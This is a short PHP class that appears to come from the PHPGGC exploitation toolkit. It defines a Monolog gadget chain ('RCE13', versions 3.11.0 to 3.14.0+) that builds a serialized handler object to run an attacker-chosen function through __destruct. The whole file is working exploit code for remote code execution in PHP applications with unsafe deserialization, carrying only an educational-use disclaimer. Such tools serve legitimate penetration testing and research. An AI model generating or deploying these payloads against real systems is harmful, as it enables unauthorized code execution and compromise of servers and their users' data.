<?php

namespace GadgetChain\Monolog;

class RCE13 extends \PHPGGC\GadgetChain\RCE\FunctionCall
{
    public static $version = '3.11.0 <= 3.14.0+';
    public static $vector = '__destruct';
    public static $author = 'mir-hossein (Mirhossein Rahmani)';
    public static $information = 'Previous LogMonsterHandler (Monolog/RCE11) + PHP-IAA-RDV trick. Please use this GC only for educational purposes or legal pentest.';

    public function generate(array $parameters)
    {
        $function = $parameters['function'];
        $parameter = $parameters['parameter'];

        return new \Monolog\Handler\LogMonsterHandler($function, $parameter);
    }
}